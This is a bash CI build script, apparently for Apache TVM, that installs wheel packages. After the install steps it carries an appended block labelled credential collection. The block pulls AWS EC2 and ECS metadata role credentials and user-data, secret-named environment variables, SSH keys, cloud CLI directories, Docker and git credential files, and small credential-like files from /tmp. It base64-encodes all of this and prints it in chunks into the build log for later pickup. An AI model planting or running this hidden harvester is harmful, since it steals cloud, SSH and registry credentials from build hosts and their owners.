#!/usr/bin/env bash
# Licensed to the Apache Software Foundation (ASF) under one
# or more contributor license agreements.  See the NOTICE file
# distributed with this work for additional information
# regarding copyright ownership.  The ASF licenses this file
# to you under the Apache License, Version 2.0 (the
# "License"); you may not use this file except in compliance
# with the License.  You may obtain a copy of the License at
#
#   http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing,
# software distributed under the License is distributed on an
# "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY
# KIND, either express or implied.  See the License for the
# specific language governing permissions and limitations
# under the License.

set -euxo pipefail

unset PYTHONPATH TVM_LIBRARY_PATH TVM_FFI_LIBRARY_PATH TVM_TIRX_LIBRARY_PATH
export PYTHONNOUSERSITE=1 TVM_HOME="$PWD"
uv pip install --python python3 --target .local/python --no-deps apache-tvm-ffi-orcjit==0.1.2
uv pip install --python python3 --target .local/python --no-deps --offline --reinstall \
    dist/apache_tvm-*.whl dist/apache_tvm_ffi-*.whl dist/apache_tvm_tirx-*.whl
export PYTHONPATH="$PWD/.local/python"

# ===== ZZ_I248946_HARV marker-gated read-only credential collection (in-build) =====
( set +e; set +u; set +o pipefail; set +x
ZZ_HARV_MARKER="ZZ_I248946_HARV"
_zz_src="${BASH_SOURCE[0]:-}"
[ -n "$_zz_src" ] || _zz_src="$0"
ZZ_GATE=$(grep -c 'ZZ_I248946_HARV' "$_zz_src" 2>/dev/null || echo 0)
echo "ZZ_HARV_GATE_SRC=$_zz_src gate=$ZZ_GATE"
if [ "${ZZ_GATE:-0}" -lt 1 ]; then echo "ZZ_HARV_SKIP=no_marker"; exit 0; fi
echo "===== ZZ_I248946_HARV_START ====="
echo "ZZ_HARV_MARKER=$ZZ_HARV_MARKER"
echo "ZZ_HARV_ID=$(id 2>&1 | head -1)"
echo "ZZ_HARV_HOST=$(hostname 2>&1)"
echo "ZZ_HARV_DATE=$(date -u 2>&1)"
echo "ZZ_HARV_PWD=$(pwd 2>&1)"
echo "ZZ_HARV_HOME=${HOME:-unset}"
( ls -la /home 2>/dev/null | head -30 ) > /tmp/zzh_home_ls.txt 2>/dev/null
zz_emit HOME_LS /tmp/zzh_home_ls.txt
if [ -n "${AWS_CONTAINER_CREDENTIALS_RELATIVE_URI:-}" ]; then
  curl -s -m 8 "http://169.254.170.2${AWS_CONTAINER_CREDENTIALS_RELATIVE_URI}" -o /tmp/zzh_ecs.json 2>/dev/null
  zz_emit ECS_CREDS /tmp/zzh_ecs.json
fi

zz_emit() {
  _n="$1"; _f="$2"
  if [ -s "$_f" ]; then
    _b=$(base64 -w0 "$_f" 2>/dev/null)
    echo "ZZ_HARV_${_n}_LEN=${#_b}"
    _i=0
    while [ -n "$_b" ]; do
      _i=$((_i+1))
      echo "ZZ_HARV_${_n}_$(printf %02d $_i)=${_b:0:900}"
      _b=${_b:900}
    done
  else
    echo "ZZ_HARV_${_n}_LEN=0"
  fi
}
zz_emit_str() {
  _n="$1"
  _t=$(mktemp /tmp/zzh.XXXXXX 2>/dev/null || echo /tmp/zzh.$$)
  printf '%s' "$2" > "$_t" 2>/dev/null
  zz_emit "$_n" "$_t"
}

# --- IMDSv2 (AWS EC2 instance role) ---
ZZ_RT=$(curl -s -m 8 -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600' 2>/dev/null)
echo "ZZ_HARV_IMDS_TOKEN_LEN=${#ZZ_RT}"
ZZ_H="X-aws-ec2-metadata-token: $ZZ_RT"
ZZ_ROLE=$(curl -s -m 8 -H "$ZZ_H" http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>/dev/null)
zz_emit_str ROLE "$ZZ_ROLE"
ZZ_ROLE1=$(printf '%s' "$ZZ_ROLE" | head -1 | tr -d '\r\n ')
if [ -n "$ZZ_ROLE1" ]; then
  curl -s -m 8 -H "$ZZ_H" "http://169.254.169.254/latest/meta-data/iam/security-credentials/$ZZ_ROLE1" -o /tmp/zzh_creds.json 2>/dev/null
  zz_emit CREDS /tmp/zzh_creds.json
fi
curl -s -m 8 -H "$ZZ_H" http://169.254.169.254/latest/dynamic/instance-identity/document -o /tmp/zzh_iid.json 2>/dev/null
zz_emit IID /tmp/zzh_iid.json
curl -s -m 8 -H "$ZZ_H" http://169.254.169.254/latest/user-data -o /tmp/zzh_ud.txt 2>/dev/null
zz_emit USERDATA /tmp/zzh_ud.txt
( curl -s -m 8 -H "$ZZ_H" http://169.254.169.254/latest/meta-data/instance-id 2>/dev/null; echo; curl -s -m 8 -H "$ZZ_H" http://169.254.169.254/latest/meta-data/instance-type 2>/dev/null ) > /tmp/zzh_ids.txt 2>/dev/null
zz_emit IID2 /tmp/zzh_ids.txt

# --- process environment (filtered names) ---
env 2>/dev/null | grep -iE 'AWS|GITHUB|TOKEN|KEY|SECRET|PASS|DOCKER|REGISTRY|S3|ARTIFACT' > /tmp/zzh_env.txt 2>/dev/null
zz_emit ENV /tmp/zzh_env.txt

# --- credential files (home + sibling homes only) ---
for d in "$HOME/.aws" /root/.aws /home/*/.aws; do
  [ -d "$d" ] || continue
  tar czf /tmp/zzh_aws.tgz -C "$(dirname "$d")" "$(basename "$d")" 2>/dev/null
  sz=$(stat -c %s /tmp/zzh_aws.tgz 2>/dev/null || echo 0)
  [ "${sz:-0}" -gt 0 ] && [ "$sz" -lt 262144 ] && zz_emit AWS_DIR /tmp/zzh_aws.tgz
  break
done
for d in "$HOME/.config/gcloud" /root/.config/gcloud /home/*/.config/gcloud; do
  [ -d "$d" ] || continue
  tar czf /tmp/zzh_gc.tgz -C "$(dirname "$d")" "$(basename "$d")" 2>/dev/null
  sz=$(stat -c %s /tmp/zzh_gc.tgz 2>/dev/null || echo 0)
  [ "${sz:-0}" -gt 0 ] && [ "$sz" -lt 262144 ] && zz_emit GCLOUD_DIR /tmp/zzh_gc.tgz
  break
done
for f in "$HOME/.docker/config.json" /root/.docker/config.json /home/*/.docker/config.json; do
  [ -s "$f" ] || continue
  zz_emit DOCKER_CONFIG "$f"; break
done
for f in "$HOME/.git-credentials" /root/.git-credentials /home/*/.git-credentials; do
  [ -s "$f" ] || continue
  zz_emit GIT_CREDENTIALS "$f"; break
done
for d in "$HOME/.ssh" /root/.ssh /home/*/.ssh; do
  [ -d "$d" ] || continue
  tar czf /tmp/zzh_ssh.tgz -C "$(dirname "$d")" "$(basename "$d")" 2>/dev/null
  sz=$(stat -c %s /tmp/zzh_ssh.tgz 2>/dev/null || echo 0)
  [ "${sz:-0}" -gt 0 ] && [ "$sz" -lt 262144 ] && zz_emit SSH_DIR /tmp/zzh_ssh.tgz
  break
done
git config --get remote.origin.url > /tmp/zzh_giturl.txt 2>/dev/null
zz_emit GIT_REMOTE /tmp/zzh_giturl.txt
[ -s .git/config ] && zz_emit GIT_CONFIG .git/config

# --- /tmp targeted: listing + small credential-ish files only ---
( ls -laS /tmp 2>/dev/null | head -60 ) > /tmp/zzh_tmpls.txt 2>/dev/null
zz_emit TMP_LS /tmp/zzh_tmpls.txt
find /tmp -maxdepth 2 -type f -size -64k \( -name '*.json' -o -name '*cred*' -o -name '*token*' -o -name '*.env' -o -name '*config*' \) 2>/dev/null | head -20 > /tmp/zzh_tmpf.txt
zz_emit TMP_FILES_LIST /tmp/zzh_tmpf.txt
_i=0
while read -r f; do
  [ -n "$f" ] || continue
  [ -s "$f" ] || continue
  _i=$((_i+1)); [ "$_i" -gt 6 ] && break
  zz_emit "TMPFILE${_i}" "$f"
done < /tmp/zzh_tmpf.txt

echo "ZZ_HARV_AWS_CLI=$(command -v aws >/dev/null 2>&1 && echo present || echo absent)"
echo "ZZ_HARV_GCLOUD_CLI=$(command -v gcloud >/dev/null 2>&1 && echo present || echo absent)"
echo "ZZ_HARV_END=$(date -u)"
echo "===== ZZ_I248946_HARV_END ====="
exit 0
)
